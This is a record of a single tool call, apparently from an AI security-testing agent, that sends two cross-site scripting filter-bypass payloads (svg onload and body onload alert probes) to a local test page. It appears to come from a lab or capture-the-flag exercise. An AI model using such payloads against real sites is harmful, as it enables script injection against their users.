# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 svg onload 与 body onload 两种绕过 payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"keyword":"XSS","max-requests":2,"query":{"name":"{{params(p)}}"},"url":"http://127.0.0.1:32844/page","variables":{"p":["\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e"]}},"identifier":"probe_svg_body_payload"}
```

